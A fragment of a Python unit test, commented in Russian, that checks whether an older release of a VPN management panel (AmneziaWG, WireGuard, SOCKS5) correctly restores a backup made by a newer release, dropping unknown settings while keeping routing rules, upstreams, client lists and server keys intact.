        b["state"]["lhost"] = {key(): "192.168.1.10"}               # «Адрес в ссылке» пользователя SOCKS5 (этап 3.2, часть 5) — незнакомое
        sc_b = awgserver.parse(b["server"]["files"]["awg0.conf"])
        sc_b.peer(dpk).extra = [("Endpoint", "198.51.100.4:4500"), ("PersistentKeepalive", "25")]
        b["server"]["files"]["awg0.conf"] = sc_b.render()
        self.put_wg(wg_conf(net="10.8.3.1/24", peers=[]))
        wg0 = rd(os.path.join(self.hd, "awgw0.conf"))
        work = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, work, True)
        with open(os.path.join(work, "backup.json"), "w") as f:
            json.dump(b, f)
        env = {**os.environ, "DATA_DIR": os.path.join(work, "data"), "DRY_RUN": "1", "PANEL_PASSWORD": "prev-test",
               "AWGR_WG_HOST_DIR": self.hd, "AWGR_SOCKS_HOST_DIR": sd, "PYTHONDONTWRITEBYTECODE": "1"}
        p = subprocess.run([sys.executable, "-I", "-c", self.DRIVER, os.path.abspath(src),
                            os.path.join(work, "backup.json")], env=env, capture_output=True, text=True, timeout=300,
                           cwd=work)
        self.assertEqual(p.returncode, 0, p.stderr[-3000:])
        out = json.loads(p.stdout.strip().splitlines()[-1])
        self.assertNotEqual(out["version"], b["panel_version"])
        self.assertEqual(out["res"], {"ok": True, "restarted": True})
        st = out["state"]
        # незнакомое отброшено; AmneziaWG — работает (выключателя прошлый выпуск не знает)
        self.assertNotIn("wg", st["settings"])
        self.assertNotIn("socks", st["settings"])          # и настройки входа SOCKS5 (этап 2.4, часть 4в)
        self.assertNotIn("awg_on", st["settings"])
        self.assertEqual((sorted(b["state"]["settings"]["in_ports"]), b["state"]["upstreams"][-1]["call"]), (["192.0.2.44", "198.51.100.20"], "198.51.100.20"))
        self.assertNotIn("in_ports", st["settings"])
        self.assertFalse([u for u in st["upstreams"] if "call" in u])
        # своё — как в копии
        new = b["state"]
        self.assertEqual([r["id"] for r in st["routing"]["rules"]], [r["id"] for r in new["routing"]["rules"]])
        mine = next(r for r in st["routing"]["rules"] if r["id"] == "r_only_wg")
        self.assertEqual((mine["enabled"], mine.get("protos")), (False, None))      # клиенты AmneziaWG под него не попадают
        self.assertNotIn("rule_protos", st["settings"])
        self.assertEqual(st["routing"]["default"], new["routing"]["default"])
        self.assertEqual(st["routing"]["balance"], {"on": False, "skip": []})
        self.assertEqual([(u["id"], u["name"]) for u in st["upstreams"]], [(u["id"], u["name"]) for u in new["upstreams"]])
        self.assertFalse([k for u in st["upstreams"] for k in u if k.startswith("width") or k == "spare"])
        rv = next(u for u in st["upstreams"] if u["id"] == "urev")
        self.assertEqual((rv["fallback"], out["ways"]["urev"]), ("block", "block"))      # мимо выхода — никогда
        self.assertIn("Endpoint = 127.0.0.1:51936", rv["config"])            # конфиг разобран, копия восстановлена целиком
        u0 = st["upstreams"][0]
        self.assertEqual(out["ways"][u0["id"]], u0.get("fallback") or "direct")         # у обычного — его резерв, как был
        self.assertEqual(sorted(st["clients"]), sorted(new["clients"]))
        self.assertEqual(sorted(x["id"] for x in st["lists"]), sorted(x["id"] for x in new["lists"]))
        there = {x["id"]: x for x in st["lists"]}
        self.assertEqual((there[kino]["source"], there[nets]["source"]), ("netflix.com\nhulu.com", "https://a.example/1\nhttps://b.example/2"))
        self.assertNotIn("unread", there[kino])
        self.assertEqual(there[mark]["source"], "ip.cn")
        r0 = st["routing"]["rules"][0]
        self.assertEqual((there[r0["lists"][0]]["source"], r0["outbound"]), (countries.IPCHECK_URL, "block"))
        self.assertEqual([r["outbound"] for r in st["routing"]["rules"] if r.get("dns") == ["77.88.8.8", "77.88.8.1"]], ["direct"])
        for k in ("client_dns", "client_mtu", "client_keepalive", "panel_dns", "shaping"):
            self.assertEqual(st["settings"].get(k), new["settings"].get(k), k)
        self.assertEqual((new["settings"]["client_dns"], len(new["settings"]["client_dns_all"])), ([], 2))     # цифр нет — там 1.1.1.1 и 1.0.0.1
        self.assertEqual(next(r["dns_all"] for r in st["routing"]["rules"] if r["id"] == "r_dns"), ["tls://ordns.he.net", "77.88.8.8"])
        # «фильтр по DNS» и запасной DNS для «Напрямую» (в исходной копии 1.26.0 — включены) 1.27.0 убрала: в её копии их
        # нет, и прошлый выпуск после восстановления работает без них (этап 2.3, часть 2а)
        src_settings = old_backup()["state"]["settings"]
        self.assertTrue(src_settings.get("dom_filter") and src_settings.get("fallback_dns_on"))
        for k in ("dom_filter", "fallback_dns", "fallback_dns_on"):
            self.assertNotIn(k, new["settings"], k)
            self.assertFalse(st["settings"].get(k), k)
        # сервер AmneziaWG — тот же ключ и те же клиенты
        got = awgserver.parse(out["conf"])
        self.assertEqual(got.get("PrivateKey"), awg.get("PrivateKey"))
        self.assertEqual([x.public_key for x in got.peers], [x.public_key for x in awg.peers])
        self.assertEqual(got.peer(dpk).extra, [("Endpoint", "198.51.100.4:4500"), ("PersistentKeepalive", "25")])
        self.assertNotIn("dial", st)
        self.assertNotIn("lhost", st)
        # сервер WireGuard прошлый выпуск не знает — его папка как была; вход SOCKS5 — тоже (раздел server_socks не читается)
        self.assertEqual(rd(os.path.join(self.hd, "awgw0.conf")), wg0)
        self.assertEqual(rd(os.path.join(sd, "socks.conf")), "[Interface]\nAddress = 10.8.6.1/24\nListenPort = 4888\n")
        self.assertEqual(sorted(os.listdir(sd)), ["socks.conf"])


if __name__ == "__main__":
    unittest.main()
